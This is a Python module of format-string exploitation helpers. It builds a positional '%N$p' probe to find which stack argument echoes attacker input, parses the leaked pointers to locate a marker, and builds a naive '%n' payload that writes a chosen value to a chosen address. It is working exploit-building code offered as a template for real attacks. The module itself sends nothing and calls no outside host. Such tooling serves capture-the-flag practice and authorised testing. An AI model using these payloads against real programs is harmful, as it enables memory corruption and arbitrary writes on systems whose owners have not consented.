"""
Format-string vulnerability helpers.

Generates probe payloads to find:
  - which stack argument position reflects attacker-controlled input
    (the classic "AAAA.%p.%p.%p.%p" probe)
  - leaked pointer values at each position, for building a leak/write
    primitive by hand

This module only builds payloads / parses output you provide; it does not
talk to a process. Pair it with pwntools, a pexpect wrapper, or your own
harness to actually send input to the target.
"""
from __future__ import annotations

from typing import List


def offset_probe(max_args: int = 20, marker: bytes = b"AAAA", spec: str = "p") -> bytes:
    """
    Build a payload like b"AAAA.%1$p.%2$p...%20$p" (positional specifiers)
    to find which argument index echoes `marker`.

    `spec` is the conversion (e.g. "p", "x", "s"); positional form (%N$spec)
    is used so each probe is a single deterministic payload instead of N
    separate sends.
    """
    parts = [marker, b"."]
    parts.append(
        ".".join(f"%{i}${spec}" for i in range(1, max_args + 1)).encode()
    )
    return b"".join(parts)


def find_marker_offset(leaked_values: List[str], marker: bytes = b"AAAA") -> int:
    """
    Given the list of %N$p outputs (as strings) from sending `offset_probe`,
    return the 1-based index whose value decodes back to `marker`
    (for a 4-byte marker shown as a little-endian hex pointer), or -1.
    """
    want_le = int.from_bytes(marker, "little")
    want_be = int.from_bytes(marker, "big")
    for i, val in enumerate(leaked_values, start=1):
        try:
            v = int(val, 16)
        except ValueError:
            continue
        if v in (want_le, want_be):
            return i
    return -1


def write_payload(offset: int, address: int, value: int, chunk: str = "n", word_size: int = 4) -> bytes:
    """
    Build a *very* naive single-write %n-style payload:
    `address` is written with `value` via the argument at `offset`.

    This is intentionally minimal (no byte-by-byte / %hn splitting for
    size, no multi-write ordering) -- real exploits typically need the
    classic split into %hn/%hhn writes per byte/half-word to control
    output length. Use this as a template to extend, not a drop-in
    exploit primitive.
    """
    addr_bytes = address.to_bytes(word_size, "little")
    pad = value
    return addr_bytes + f"%{pad}d%{offset}${chunk}".encode()
